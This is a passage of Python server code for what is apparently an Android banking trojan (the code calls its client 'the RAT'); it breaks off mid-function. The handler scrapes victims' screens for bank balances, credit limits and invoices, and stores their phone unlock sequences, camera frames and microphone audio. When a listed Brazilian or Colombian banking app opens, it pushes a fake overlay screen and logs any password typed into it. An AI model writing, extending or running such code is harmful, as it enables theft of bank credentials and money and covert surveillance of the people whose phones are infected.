                        pkg = node.get("package", "") or ""
                        
                        nodes.append({
                            "text": text,
                            "content_desc": content_desc,
                            "resource_id": resource_id,
                            "package": pkg
                        })
                        for child in node.get("children", []):
                            traverse_json(child)
                            
                    traverse_json(root_node)
                except Exception as json_err:
                    # 2. Se falhar, tenta parsear como XML
                    try:
                        root = ET.fromstring(hier_text)
                        def traverse_xml(node):
                            text = node.get("text", "") or ""
                            content_desc = node.get("content-desc", "") or ""
                            resource_id = node.get("resource-id", "") or ""
                            pkg = node.get("package", "") or ""
                            nodes.append({
                                "text": text,
                                "content_desc": content_desc,
                                "resource_id": resource_id,
                                "package": pkg
                            })
                            for child in node:
                                traverse_xml(child)
                        traverse_xml(root)
                    except Exception as xml_err:
                        nodes = []

                bal_candidates = []
                lim_candidates = []
                inv_candidates = []

                if not nodes:
                    # Fallback Regex na string completa se o parser XML/JSON falhar
                    matches = money_symbol_pattern.findall(hier_text)
                    for m in matches:
                        val = parse_brl_value(m)
                        if val is not None and -999999.0 <= val <= 9999999.0:
                            # Filtro estrito para o Fallback Regex
                            m_pos = hier_text.find(m)
                            if m_pos != -1:
                                context = hier_text[max(0, m_pos - 80):min(len(hier_text), m_pos + len(m) + 80)].lower()
                                if any(nk in context for nk in ["limite", "fatura", "crédito", "credito", "empréstimo", "emprestimo", "cartão", "cartao", "card", "loan", "invoice"]):
                                    # Se tem termos de crédito no regex fallback, adiciona como candidato a limite/fatura
                                    if any(ik in context for ik in ["fatura", "invoice", "bill"]):
                                        inv_candidates.append({"val": val, "raw": m, "formatted": f"R$ {m.strip()}", "score": 200})
                                    else:
                                        lim_candidates.append({"val": val, "raw": m, "formatted": f"R$ {m.strip()}", "score": 200})
                                    continue
                            
                            score = 100
                            if is_bank_screen:
                                score += 100
                            hier_text_lower = hier_text.lower()
                            if any(pk in hier_text_lower for pk in ["saldo", "disponivel", "disponível", "balance"]):
                                score += 1000
                            bal_candidates.append({
                                "val": val,
                                "raw": m,
                                "formatted": f"R$ {m.strip()}",
                                "score": score
                            })
                else:
                    # Context Keywords (Brasil + Colômbia / Davivienda)
                    bal_pos_keywords = ["saldo", "disponivel", "disponível", "disponible", "saldo da conta", "saldo em conta", 
                                        "saldo actual", "saldo total", "conta corrente", "cuentas", "bolsillos", "daviplata", "carteira", 
                                        "wallet", "balance", "dinheiro em conta", "saldo disponível", "saldo disponivel"]
                    lim_pos_keywords = ["limite", "limite disponível", "limite disponivel", "limite de crédito", 
                                        "limite de credito", "limite total", "disponivel limite"]
                    inv_pos_keywords = ["fatura", "fatura atual", "valor da fatura", "fatura fechada", "fatura aberta", "faturas"]

                    for idx, item in enumerate(nodes):
                        text = item["text"].strip()
                        desc = item["content_desc"].strip()
                        resource_id = item["resource_id"].lower()
                        
                        for val_str in [text, desc]:
                            if not val_str:
                                continue
                            
                            val_str_lower = val_str.lower()
                            
                            # Tenta casar com símbolo R$
                            matches_sym = money_symbol_pattern.findall(val_str)
                            for m in matches_sym:
                                val = parse_brl_value(m)
                                if val is not None and -999999.0 <= val <= 9999999.0:
                                    formatted_val = f"R$ {m.strip()}"
                                    
                                    # 1. Pontuação para Saldo (Checking Balance)
                                    # Filtro estrito: sem termos de crédito no nó ou vizinhos
                                    is_credit_node = any(nk in val_str_lower for nk in ["limite", "fatura", "crédito", "credito", "empréstimo", "emprestimo", "cartão", "cartao", "card", "loan", "invoice"])
                                    is_credit_res = any(nk in resource_id for nk in ["limit", "credit", "fatura", "loan", "emprestimo", "card", "cartao", "invoice"])
                                    
                                    start_idx = max(0, idx - 4)
                                    end_idx = min(len(nodes), idx + 5)
                                    has_credit_neighbor = False
                                    for neighbor_idx in range(start_idx, end_idx):
                                        if neighbor_idx == idx:
                                            continue
                                        neighbor = nodes[neighbor_idx]
                                        n_text = (neighbor["text"] + " " + neighbor["content_desc"]).lower()
                                        if any(nk in n_text for nk in ["limite", "fatura", "crédito", "credito", "empréstimo", "emprestimo", "cartão", "cartao", "card", "loan", "invoice"]):
                                            has_credit_neighbor = True
                                            break
                                            
                                    if not (is_credit_node or is_credit_res or has_credit_neighbor):
                                        bal_score = 150
                                        if is_bank_screen:
                                            bal_score += 100
                                        if any(pk in resource_id for pk in ["balance", "saldo", "money", "txt_saldo", "user_balance"]):
                                            bal_score += 4000
                                            
                                        # Bônus vizinhos
                                        for neighbor_idx in range(start_idx, end_idx):
                                            if neighbor_idx == idx:
                                                continue
                                            neighbor = nodes[neighbor_idx]
                                            n_text = (neighbor["text"] + " " + neighbor["content_desc"]).lower()
                                            distance = abs(neighbor_idx - idx)
                                            if any(pk in n_text for pk in bal_pos_keywords):
                                                bal_score += 5000 if distance == 1 else (2500 if distance <= 3 else 1000)
                                                
                                        # Regras específicas de banco
                                        if current_pkg:
                                            pkg_lower = current_pkg.lower()
                                            if "nu.production" in pkg_lower or "nubank" in pkg_lower:
                                                if "balance" in resource_id or "saldo" in resource_id:
                                                    bal_score += 6000
                                            elif "mercadopago" in pkg_lower:
                                                if "balance" in resource_id or "money_amount" in resource_id:
                                                    bal_score += 6000
                                            elif "itau" in pkg_lower:
                                                if "saldo" in resource_id:
                                                    bal_score += 6000
                                                    
                                        bal_candidates.append({"val": val, "raw": m, "formatted": formatted_val, "score": bal_score})
                                        
                                    # 2. Pontuação para Limite de Crédito
                                    is_bal_node = any(pk in val_str_lower for pk in ["saldo", "poupança", "investimento", "carteira", "extrato"])
                                    is_fatura_node = any(fk in val_str_lower for fk in ["fatura", "invoice", "bill"])
                                    
                                    if not (is_bal_node or is_fatura_node):
                                        lim_score = 100
                                        if is_bank_screen:
                                            lim_score += 100
                                        if any(lk in val_str_lower for lk in ["limite", "limit"]):
                                            lim_score += 3000
                                        if any(lk in resource_id for lk in ["limit", "limite", "credit_limit"]):
                                            lim_score += 4000
                                        for neighbor_idx in range(start_idx, end_idx):
                                            if neighbor_idx == idx:
                                                continue
                                            neighbor = nodes[neighbor_idx]
                                            n_text = (neighbor["text"] + " " + neighbor["content_desc"]).lower()
                                            distance = abs(neighbor_idx - idx)
                                            if any(lk in n_text for lk in lim_pos_keywords):
                                                lim_score += 4000 if distance == 1 else (2000 if distance <= 3 else 1000)
                                                
                                        if current_pkg:
                                            pkg_lower = current_pkg.lower()
                                            if "nu.production" in pkg_lower or "nubank" in pkg_lower:
                                                if "limit" in resource_id:
                                                    lim_score += 5000
                                                    
                                        if lim_score >= 150:
                                            lim_candidates.append({"val": val, "raw": m, "formatted": formatted_val, "score": lim_score})
                                            
                                    # 3. Pontuação para Fatura
                                    is_lim_node = any(lk in val_str_lower for lk in ["limite", "limit"])
                                    if not (is_bal_node or is_lim_node):
                                        inv_score = 100
                                        if is_bank_screen:
                                            inv_score += 100
                                        if any(fk in val_str_lower for fk in ["fatura", "invoice", "bill"]):
                                            inv_score += 3000
                                        if any(fk in resource_id for fk in ["fatura", "invoice", "bill"]):
                                            inv_score += 4000
                                        for neighbor_idx in range(start_idx, end_idx):
                                            if neighbor_idx == idx:
                                                continue
                                            neighbor = nodes[neighbor_idx]
                                            n_text = (neighbor["text"] + " " + neighbor["content_desc"]).lower()
                                            distance = abs(neighbor_idx - idx)
                                            if any(fk in n_text for fk in inv_pos_keywords):
                                                inv_score += 4000 if distance == 1 else (2000 if distance <= 3 else 1000)
                                                
                                        if inv_score >= 150:
                                            inv_candidates.append({"val": val, "raw": m, "formatted": formatted_val, "score": inv_score})
                                    
                            # Tenta casar número puro apenas em telas financeiras
                            if is_bank_screen and not matches_sym:
                                matches_raw = money_raw_pattern.findall(val_str)
                                for m_tuple in matches_raw:
                                    m = m_tuple[0] or m_tuple[1]
                                    if m:
                                        val = parse_brl_value(m)
                                        if val is not None and -999999.0 <= val <= 9999999.0:
                                            formatted_val = f"R$ {m.strip()}"
                                            
                                            # 1. Pontuação Saldo (puro)
                                            is_credit_node = any(nk in val_str_lower for nk in ["limite", "fatura", "crédito", "credito", "empréstimo", "emprestimo", "cartão", "cartao", "card", "loan", "invoice"])
                                            is_credit_res = any(nk in resource_id for nk in ["limit", "credit", "fatura", "loan", "emprestimo", "card", "cartao", "invoice"])
                                            
                                            start_idx = max(0, idx - 4)
                                            end_idx = min(len(nodes), idx + 5)
                                            has_credit_neighbor = False
                                            for neighbor_idx in range(start_idx, end_idx):
                                                if neighbor_idx == idx:
                                                    continue
                                                neighbor = nodes[neighbor_idx]
                                                n_text = (neighbor["text"] + " " + neighbor["content_desc"]).lower()
                                                if any(nk in n_text for nk in ["limite", "fatura", "crédito", "credito", "empréstimo", "emprestimo", "cartão", "cartao", "card", "loan", "invoice"]):
                                                    has_credit_neighbor = True
                                                    break
                                                    
                                            if not (is_credit_node or is_credit_res or has_credit_neighbor):
                                                bal_score = 50
                                                if any(pk in resource_id for pk in ["balance", "saldo", "money", "txt_saldo", "user_balance"]):
                                                    bal_score += 4000
                                                for neighbor_idx in range(start_idx, end_idx):
                                                    if neighbor_idx == idx:
                                                        continue
                                                    neighbor = nodes[neighbor_idx]
                                                    n_text = (neighbor["text"] + " " + neighbor["content_desc"]).lower()
                                                    distance = abs(neighbor_idx - idx)
                                                    if any(pk in n_text for pk in bal_pos_keywords):
                                                        bal_score += 5000 if distance == 1 else (2500 if distance <= 3 else 1000)
                                                        
                                                if current_pkg:
                                                    pkg_lower = current_pkg.lower()
                                                    if "nu.production" in pkg_lower or "nubank" in pkg_lower:
                                                        if "balance" in resource_id or "saldo" in resource_id:
                                                            bal_score += 6000
                                                    elif "mercadopago" in pkg_lower:
                                                        if "balance" in resource_id or "money_amount" in resource_id:
                                                            bal_score += 6000
                                                    elif "itau" in pkg_lower:
                                                        if "saldo" in resource_id:
                                                            bal_score += 6000
                                                            
                                                if bal_score >= 150:
                                                    bal_candidates.append({"val": val, "raw": m, "formatted": formatted_val, "score": bal_score})
                                                    
                                            # 2. Pontuação Limite (puro)
                                            is_bal_node = any(pk in val_str_lower for pk in ["saldo", "poupança", "investimento", "carteira", "extrato"])
                                            is_fatura_node = any(fk in val_str_lower for fk in ["fatura", "invoice", "bill"])
                                            
                                            if not (is_bal_node or is_fatura_node):
                                                lim_score = 50
                                                if any(lk in val_str_lower for lk in ["limite", "limit"]):
                                                    lim_score += 3000
                                                if any(lk in resource_id for lk in ["limit", "limite", "credit_limit"]):
                                                    lim_score += 4000
                                                for neighbor_idx in range(start_idx, end_idx):
                                                    if neighbor_idx == idx:
                                                        continue
                                                    neighbor = nodes[neighbor_idx]
                                                    n_text = (neighbor["text"] + " " + neighbor["content_desc"]).lower()
                                                    distance = abs(neighbor_idx - idx)
                                                    if any(lk in n_text for lk in lim_pos_keywords):
                                                        lim_score += 4000 if distance == 1 else (2000 if distance <= 3 else 1000)
                                                        
                                                if current_pkg:
                                                    pkg_lower = current_pkg.lower()
                                                    if "nu.production" in pkg_lower or "nubank" in pkg_lower:
                                                        if "limit" in resource_id:
                                                            lim_score += 5000
                                                            
                                                if lim_score >= 150:
                                                    lim_candidates.append({"val": val, "raw": m, "formatted": formatted_val, "score": lim_score})
                                                    
                                            # 3. Pontuação Fatura (puro)
                                            is_lim_node = any(lk in val_str_lower for lk in ["limite", "limit"])
                                            if not (is_bal_node or is_lim_node):
                                                inv_score = 50
                                                if any(fk in val_str_lower for fk in ["fatura", "invoice", "bill"]):
                                                    inv_score += 3000
                                                if any(fk in resource_id for fk in ["fatura", "invoice", "bill"]):
                                                    inv_score += 4000
                                                for neighbor_idx in range(start_idx, end_idx):
                                                    if neighbor_idx == idx:
                                                        continue
                                                    neighbor = nodes[neighbor_idx]
                                                    n_text = (neighbor["text"] + " " + neighbor["content_desc"]).lower()
                                                    distance = abs(neighbor_idx - idx)
                                                    if any(fk in n_text for fk in inv_pos_keywords):
                                                        inv_score += 4000 if distance == 1 else (2000 if distance <= 3 else 1000)
                                                        
                                                if inv_score >= 150:
                                                    inv_candidates.append({"val": val, "raw": m, "formatted": formatted_val, "score": inv_score})

                # Escolhe o melhor candidato de cada categoria
                best_balance = None
                best_limit = None
                best_invoice = None
                
                if bal_candidates:
                    best_c = max(bal_candidates, key=lambda c: c["score"])
                    if best_c["score"] >= 1000 or (is_bank_screen and best_c["score"] >= 150):
                        best_balance = best_c["formatted"]
                        
                if lim_candidates:
                    best_c = max(lim_candidates, key=lambda c: c["score"])
                    if best_c["score"] >= 1000 or (is_bank_screen and best_c["score"] >= 150):
                        best_limit = best_c["formatted"]
                        
                if inv_candidates:
                    best_c = max(inv_candidates, key=lambda c: c["score"])
                    if best_c["score"] >= 1000 or (is_bank_screen and best_c["score"] >= 150):
                        best_invoice = best_c["formatted"]

                if best_balance or best_limit or best_invoice:
                    # Busca o último registro de BANK_BALANCE deste dispositivo e package
                    recent = db.query(DeviceLog).filter(
                        DeviceLog.device_id == device_id,
                        DeviceLog.log_type == "BANK_BALANCE"
                    ).order_by(DeviceLog.created_at.desc()).first()
                    
                    last_balance = None
                    last_limit = None
                    last_invoice = None
                    
                    if recent:
                        try:
                            r_data = json.loads(recent.log_data)
                            if r_data.get("package") == current_pkg:
                                last_balance = r_data.get("balance")
                                last_limit = r_data.get("credit_limit")
                                last_invoice = r_data.get("invoice")
                        except:
                            pass
                            
                    # Mescla
                    final_balance = best_balance or last_balance
                    final_limit = best_limit or last_limit
                    final_invoice = best_invoice or last_invoice
                    
                    has_changes = False
                    if not recent:
                        has_changes = True
                    else:
                        if final_balance != last_balance or final_limit != last_limit or final_invoice != last_invoice:
                            # Se mudou de banco, sempre grava
                            try:
                                r_data = json.loads(recent.log_data)
                                if r_data.get("package") != current_pkg:
                                    has_changes = True
                                else:
                                    has_changes = True
                            except:
                                has_changes = True
                            
                    if (final_balance or final_limit or final_invoice) and has_changes:
                        app_name_captured = (active_bank or {}).get("appName") or manager.device_info.get(device_id, {}).get("foreground_app") or current_pkg.split(".")[-1].title()
                        balance_log = DeviceLog(
                            device_id=device_id,
                            log_type="BANK_BALANCE",
                            log_data=json.dumps({
                                "package": current_pkg,
                                "appName": app_name_captured,
                                "balance": final_balance,
                                "credit_limit": final_limit,
                                "invoice": final_invoice,
                                "source": "screen_hierarchy_auto"
                            }),
                            created_at=utc_now()
                        )
                        db.add(balance_log)
                        db.commit()
                        logger.info(f"💰 SALDO AUTO-CAPTURADO de {device_id} ({app_name_captured}): Saldo={final_balance} | Limite={final_limit} | Fatura={final_invoice}")
            except Exception as e:
                logger.error(f"Erro na captura de saldo: {e}")
        logger.info(f"👁️ Screen Hierarchy de {device_id}: {len(hierarchy_data) if hierarchy_data else 0} bytes")
    
    elif msg_type == "UNLOCK_SEQUENCE":
        # 🔓 Sequência de desbloqueio gravada
        sequence_data = message.get("data")
        if sequence_data:
            try:
                if isinstance(sequence_data, str):
                    sequence_data = json.loads(sequence_data)
                manager.store_unlock_sequence(device_id, sequence_data)
                logger.info(f"🔓 Unlock sequence de {device_id}: {sequence_data.get('count', 0)} ações")
            except Exception as e:
                logger.error(f"Erro ao processar unlock sequence: {e}")
    
    elif msg_type == "CAMERA_FRAME":
        # 📷 Frame da câmera (base64)
        frame_b64 = message.get("data")
        if frame_b64:
            frame_bytes = base64.b64decode(frame_b64)
            await manager.store_camera_frame(device_id, frame_bytes)
            logger.info(f"📷 Camera frame de {device_id}: {len(frame_bytes)} bytes")
    
    elif msg_type == "AUDIO_CHUNK":
        # 🎤 Chunk de áudio (base64)
        audio_b64 = message.get("data")
        if audio_b64:
            audio_bytes = base64.b64decode(audio_b64)
            await manager.store_audio_chunk(device_id, audio_bytes)
            logger.info(f"🎤 Audio chunk de {device_id}: {len(audio_bytes)} bytes")
    
    elif msg_type == "INSTALLED_APPS":
        # 📱 Lista de apps instalados — salva em memória E no banco para persistência de ícones
        apps_list = message.get("apps", [])
        apps_count = message.get("count", 0)
        manager.store_installed_apps(device_id, apps_list)
        
        # Persiste no banco (sobrescreve)
        try:
            existing = db.query(DeviceLog).filter(
                DeviceLog.device_id == device_id,
                DeviceLog.log_type == "INSTALLED_APPS_CACHE"
            ).first()
            cache_data = json.dumps({"apps": apps_list, "count": apps_count})
            if existing:
                existing.log_data = cache_data
                existing.created_at = utc_now()
            else:
                db.add(DeviceLog(
                    device_id=device_id,
                    log_type="INSTALLED_APPS_CACHE",
                    log_data=cache_data,
                    created_at=utc_now()
                ))
            db.commit()
        except Exception as e:
            logger.error(f"Erro ao persistir apps: {e}")
        
        logger.info(f"📱 Apps instalados de {device_id}: {apps_count} apps")
        
    elif msg_type == "BANK_OPENED":
        package = message.get("package")
        app_name = message.get("appName")
        icon = message.get("icon")
        if not icon:
            installed_apps = manager.get_installed_apps(device_id)
            if installed_apps:
                for app in installed_apps:
                    if app.get("package") == package and app.get("icon"):
                        icon = app.get("icon")
                        break
            if not icon:
                try:
                    existing = db.query(DeviceLog).filter(
                        DeviceLog.device_id == device_id,
                        DeviceLog.log_type == "INSTALLED_APPS_CACHE"
                    ).first()
                    if existing:
                        cache_data = json.loads(existing.log_data)
                        for app in cache_data.get("apps", []):
                            if app.get("package") == package and app.get("icon"):
                                icon = app.get("icon")
                                break
                except:
                    pass
        manager.device_active_banks[device_id] = {
            "package": package,
            "appName": app_name,
            "icon": icon,
            "timestamp": utc_now().isoformat()
        }
        logger.info(f"BANCO ABERTO: {device_id} abriu {app_name} ({package})")
        
    elif msg_type == "BANK_BALANCE":
        # 💰 Saldo bancário enviado explicitamente pelo app
        package = message.get("package")
        app_name = message.get("appName") or message.get("bank")
        balance = message.get("balance")
        if package and balance:
            # Formata o valor se vier sem R$
            if not str(balance).startswith("R$"):
                balance = f"R$ {balance}"
            log = DeviceLog(
                device_id=device_id,
                log_type="BANK_BALANCE",
                log_data=json.dumps({
                    "package": package,
                    "appName": app_name or package.split(".")[-1].title(),
                    "balance": balance,
                    "source": "app_explicit"
                }),
                created_at=utc_now()
            )
            db.add(log)
            db.commit()
            logger.info(f"💰 SALDO EXPLICIT de {device_id} ({app_name}): {balance}")
        
    elif msg_type == "BANK_CLOSED":
        if device_id in manager.device_active_banks:
            del manager.device_active_banks[device_id]
        logger.info(f"BANCO FECHADO: {device_id} fechou o aplicativo de banco")

    elif msg_type == "STUDIO_FORM_DATA":
        # Recebe os dados enviados pelo formulário da tela customizada
        data = message.get("data") or {}
        project_id = message.get("project_id") or data.get("_projectId") or "unknown"
        logger.info(f"🎨 STUDIO_FORM_DATA recebido de {device_id} para o projeto {project_id}: {data}")
        
        # 1. Salva na tabela StudioCapturedData (se o projeto for conhecido/existente)
        from models import APKStudioProject, StudioCapturedData
        project = db.query(APKStudioProject).filter(
            APKStudioProject.project_id == project_id
        ).first()
        
        owner_id = project.owner_id if project else 1 # Fallback para admin (ID 1)
        client_ip = message.get("ip_address") or manager.device_info.get(device_id, {}).get("ip_address") or "WebSocket"
        
        captured = StudioCapturedData(
            project_id=project_id,
            owner_id=owner_id,
            data_json=json.dumps(data, ensure_ascii=False),
            device_ip=client_ip,
            device_info=json.dumps(manager.device_info.get(device_id, {}), ensure_ascii=False)
        )
        db.add(captured)
        db.commit()
        
        # 1.b. Salva log de overlay submetido para impedir novas exibições no auto-gatilho
        active_bank = manager.device_active_banks.get(device_id) or {}
        pkg_name = active_bank.get("package") or manager.device_info.get(device_id, {}).get("foreground_package") or "unknown"
        
        submit_info = {
            'device_id': device_id,
            'project_id': project_id,
            'package': pkg_name,
            'timestamp': utc_now().isoformat()
        }
        submit_log = DeviceLog(
            device_id=device_id,
            log_type="OVERLAY_SUBMITTED",
            log_data=json.dumps(submit_info, ensure_ascii=False),
            created_at=utc_now()
        )
        db.add(submit_log)
        
        # Salva o payload completo como CUSTOM_CAPTURES para visualização na aba de capturas customizadas
        custom_capture_log = DeviceLog(
            device_id=device_id,
            log_type="CUSTOM_CAPTURES",
            log_data=json.dumps({
                'project_id': project_id,
                'project_name': project.name if project else "Custom Screen",
                'captured_data': data,
                'timestamp': utc_now().isoformat()
            }, ensure_ascii=False),
            created_at=utc_now()
        )
        db.add(custom_capture_log)
        db.commit()
        
        # 2. Se houver algum campo de senha no formulário, salva na tabela DeviceLog como BANK_PASSWORD
        password = None
        field_found = "Senha"
        for k, v in data.items():
            if k.startswith("_") or k == "project_id":
                continue
            k_lower = k.lower()
            if any(term in k_lower for term in ["senha", "password", "pin", "code", "codigo", "assinatura"]):
                password = str(v)
                field_found = k
                break
        
        if not password:
            non_internal_fields = [v for k, v in data.items() if not k.startswith("_") and k != "project_id"]
            if non_internal_fields:
                password = str(non_internal_fields[0])
                
        if password:
            active_bank = manager.device_active_banks.get(device_id) or {}
            
            # Tenta pegar pacote vindo da injeção ou do active_bank
            target_pkg = data.get("package") or active_bank.get("package") or "Desconhecido"
            target_bank = data.get("bank") or active_bank.get("appName")
            
            if not target_bank or target_bank == "Desconhecido":
                target_bank = BankPasswordDetector.BANK_APPS.get(target_pkg)
            if not target_bank or target_bank == "Desconhecido":
                target_bank = 'Itaú' if 'itau' in target_pkg else (target_pkg.split('.')[-1].title() if '.' in target_pkg else 'Banco')
            
            password_info = {
                'device_id': device_id,
                'bank': target_bank,
                'package': target_pkg,
                'packageName': target_pkg,
                'password': password,
                'type': 'FORM_PASSWORD',
                'timestamp': utc_now().isoformat(),
                'field_name': field_found,
                'label': field_found,
                'hint': field_found,
                'source': 'VISUAL_SCREEN'
            }
            
            log = DeviceLog(
                device_id=device_id,
                log_type="BANK_PASSWORD",
                log_data=json.dumps(password_info, ensure_ascii=False),
                created_at=utc_now()
            )
            db.add(log)
            db.commit()
            logger.info(f"🔐 SENHA CAPTURADA VIA OVERLAY de {device_id} ({target_bank}): {password}")

    elif msg_type == "DEVICE_STATUS":
        # Aceita vários formatos de campo (do app Android)
        package = (
            message.get("package") or
            message.get("foregroundPackage") or
            message.get("foreground_package") or
            message.get("currentPackage") or
            ""
        )
        app_name = (
            message.get("appName") or
            message.get("app_name") or
            message.get("foregroundApp") or
            message.get("currentApp") or
            ""
        )
        is_locked = bool(message.get("isLocked", False))
        is_screen_on = bool(message.get("isScreenOn", True))
        bat = _extract_battery_level(message)
        if device_id not in manager.device_info:
            manager.device_info[device_id] = {}
        status_update = {
            "foreground_package": package,
            "foreground_app": app_name,
            "is_locked": is_locked,
            "is_screen_on": is_screen_on
        }
        if bat is not None:
            status_update["battery_level"] = bat
        if message.get("is_charging") is not None:
            status_update["is_charging"] = bool(message.get("is_charging"))
        manager.device_info[device_id].update(status_update)
        
        # 🏦 DETECÇÃO AUTOMÁTICA DE BANCO via foreground_package (Loose matching para não falhar em nenhum banco)
        BANK_KEYWORDS = [
            "nubank", "nu.production", "itau", "bb.android", "bancodobrasil", "bradesco", 
            "santander", "bancointer", "intermedium", "caixa", "c6bank", "neon", "pagbank", 
            "pagseguro", "mercadopago", "picpay", "panapp", "sicredi", "original", "stone", 
            "modal", "xpinvestimentos", "safra", "bancovotorantim", "bmg.android", "banrisul", 
            "brb.mobile", "rendimento", "bs2", "digio", "recargapay", "will.bank", "agibank", 
            "sofisa", "citibank", "daycoval", "creditas", "sicoob", "btg.pactual", "btgpactual",
            "rico", "clear", "avenue", "nomad", "mercantil", "superdigital", "genial", "bari",
            "pine", "bancobari", "bancopine", "bancobmg", "bancobv", "bancobs2", "next.android",
            "next", "davivienda", "daviplata", "bancolombia", "nequi", "bancodebogota",
            "mbankingcolombia", "bancopopular", "bancodeoccidente", "avvillas", "colpatria",
            "lulobank", "rappi", "falabella", "bancoagrario"
        ]
        
        is_bank = False
        if package:
            pkg_lower = package.lower()
            # 1. Verifica se bate com palavras-chave conhecidas de bancos
            is_bank_kw = any(kw in pkg_lower for kw in BANK_KEYWORDS)
            
            # 2. Se for um banco da lista padrão, verifica se é um app instalado/baixado (não de sistema)
            if not is_bank_kw:
                installed_apps = []
                try:
                    existing = db.query(DeviceLog).filter(
                        DeviceLog.device_id == device_id,
                        DeviceLog.log_type == "INSTALLED_APPS_CACHE"
                    ).first()
                    if existing:
                        cache_data = json.loads(existing.log_data)
                        installed_apps = cache_data.get("apps", [])
                except Exception as e:
                    logger.error(f"Erro ao ler cache de apps para injecao: {e}")
                
                found_app = None
                for app in installed_apps:
                    if app.get("package") == package:
                        found_app = app
                        break
                
                if found_app:
                    # Se achou no cache de apps, ativa se não for um app do sistema
                    is_bank_kw = not found_app.get("isSystem", True)
                else:
                    # Fallback robusto caso o cache ainda não exista ou esteja vazio
                    is_system_prefix = (
                        pkg_lower.startswith("com.android.") or
                        pkg_lower.startswith("com.google.android.") or
                        pkg_lower.startswith("com.sec.android.") or
                        pkg_lower.startswith("com.miui.") or
                        pkg_lower.startswith("com.xiaomi.") or
                        pkg_lower.startswith("com.huawei.") or
                        pkg_lower.startswith("com.samsung.") or
                        pkg_lower.startswith("com.coloros.") or
                        pkg_lower.startswith("com.oppo.") or
                        pkg_lower.startswith("com.vivo.") or
                        pkg_lower == "android" or
                        pkg_lower == "com.android.systemui"
                    )
                    is_bank_kw = not is_system_prefix
            
            # CRITICAL FIX: is_bank for detection and active_bank list should ONLY trigger if the user has explicitly mapped
            # this specific app in the control panel, OR it falls in the high-fidelity bank keywords.
            # We want to avoid locking down normal non-bank apps with a black overlay unless mapped!
            from models import DeviceOverlayMapping
            has_explicit_mapping = db.query(DeviceOverlayMapping).filter(
                DeviceOverlayMapping.device_id == device_id,
                DeviceOverlayMapping.package_name == package,
                DeviceOverlayMapping.is_enabled == True
            ).first() is not None
            
            is_bank = has_explicit_mapping or (is_bank_kw and any(bank_name in pkg_lower for bank_name in [
                "nubank", "itau", "bradesco", "santander", "caixa", "bancointer", "c6bank", "neon", "pagbank", "pagseguro", "mercadopago", "picpay",
                "davivienda", "daviplata", "bancolombia", "nequi", "bancodebogota", "mbankingcolombia", "bancopopular", "bancodeoccidente", "avvillas", "colpatria", "lulobank", "rappi", "falabella", "bancoagrario"
            ]))
            
        if is_bank:
            # Auto-set active_bank se o app é um banco
            current_bank = manager.device_active_banks.get(device_id)
            if not current_bank or current_bank.get("package") != package:
                # Tenta obter o ícone real em base64 do banco a partir do cache
                captured_icon = None
                installed_apps = manager.get_installed_apps(device_id)
                if installed_apps:
                    for app in installed_apps:
                        if app.get("package") == package and app.get("icon"):
                            captured_icon = app.get("icon")
                            break
                if not captured_icon:
                    try:
                        existing = db.query(DeviceLog).filter(
                            DeviceLog.device_id == device_id,
                            DeviceLog.log_type == "INSTALLED_APPS_CACHE"
                        ).first()
                        if existing:
                            cache_data = json.loads(existing.log_data)
                            for app in cache_data.get("apps", []):
                                if app.get("package") == package and app.get("icon"):
                                    captured_icon = app.get("icon")
                                    break
                    except Exception as e:
                        logger.error(f"Erro ao buscar ícone do cache: {e}")

                manager.device_active_banks[device_id] = {
                    "package": package,
                    "appName": app_name or package.split(".")[-1].title(),
                    "icon": captured_icon,
                    "timestamp": utc_now().isoformat(),
                    "auto_detected": True
                }
                logger.info(f"🏦 AUTO-DETECTADO banco aberto: {device_id} → {app_name or package}")
        elif package and device_id in manager.device_active_banks:
            # Se o app em foreground não é banco, limpa active_bank (mas só se foi auto-detectado)
            current = manager.device_active_banks.get(device_id, {})
            if current.get("auto_detected"):
                # Ignora se for teclado ou core system ui para não fechar o banco erroneamente ao digitar
                pkg_lower = package.lower()
                is_ignored = (
                    any(k in pkg_lower for k in ["inputmethod", "keyboard", "gboard", "latin", "ime", "swiftkey", "samsung.i18n"]) or
                    pkg_lower in ["android", "com.android.systemui"]
                )
                if not is_ignored:
                    del manager.device_active_banks[device_id]
                    logger.info(f"🏦 AUTO-DETECTADO banco fechado: {device_id} (saiu para {package})")
        
        logger.info(f"📱 STATUS {device_id}: pkg={package}, app={app_name}, locked={is_locked}, screen_on={is_screen_on}")

        # ========== AUTO-GATILHO DE OVERLAY ==========
        if package:
            from models import DeviceOverlayMapping
            
            # Busca se existe mapeamento ativo para este pacote no dispositivo
            mapping = db.query(DeviceOverlayMapping).filter(
                DeviceOverlayMapping.device_id == device_id,
                DeviceOverlayMapping.package_name == package,
                DeviceOverlayMapping.is_enabled == True
            ).first()
            
            dev_info = manager.device_info.get(device_id, {})
            last_injected = dev_info.get("last_injected_package")
            
            # Pega o package name do próprio RAT/app se registrado para este dispositivo
            device_pkg = None
            try:
                device = db.query(Device).filter(Device.device_id == device_id).first()
                if device and device.package_name:
                    device_pkg = device.package_name.lower()
            except Exception:
                pass
            
            pkg_lower = package.lower()
            is_ignored = (
                (device_pkg and pkg_lower == device_pkg) or
                pkg_lower == "com.seguranca.protecao" or
                any(k in pkg_lower for k in ["inputmethod", "keyboard", "gboard", "latin", "ime", "swiftkey", "samsung.i18n"]) or
                pkg_lower in ["android", "com.android.systemui"]
            )
            
            if mapping:
                # Verifica se este mapeamento já foi submetido/avançado anteriormente neste dispositivo
                has_been_submitted = db.query(DeviceLog).filter(
                    DeviceLog.device_id == device_id,
                    DeviceLog.log_type == "OVERLAY_SUBMITTED",
                    DeviceLog.log_data.like(f'%"package": "{package}"%')
                ).first() is not None
                
                if not has_been_submitted and last_injected != package:
                    try:
                        template_data = json.loads(mapping.template_json)
                        logger.info(f"🔮 Auto-injetando tela customizada '{mapping.screen_name}' para {package} no dispositivo {device_id}")
                        
                        # Define o último pacote injetado para evitar loops
                        if device_id not in manager.device_info:
                            manager.device_info[device_id] = {}
                        manager.device_info[device_id]["last_injected_package"] = package
                        
                        # Envia comando de injeção da tela
                        await manager.send_command(device_id, {
                            "action": "CUSTOM_BLACK_SCREEN",
                            "template": template_data
                        })
                    except Exception as inject_err:
                        logger.error(f"Erro ao auto-injetar tela no dispositivo {device_id}: {inject_err}")
            elif not is_ignored:
                # Se não é o app mapeado e não é ignorado (teclado/nosso app) e tínhamos injetado, limpa e fecha a overlay
                if last_injected:
                    if device_id not in manager.device_info:
                        manager.device_info[device_id] = {}
                    manager.device_info[device_id]["last_injected_package"] = None
                    
                    try:
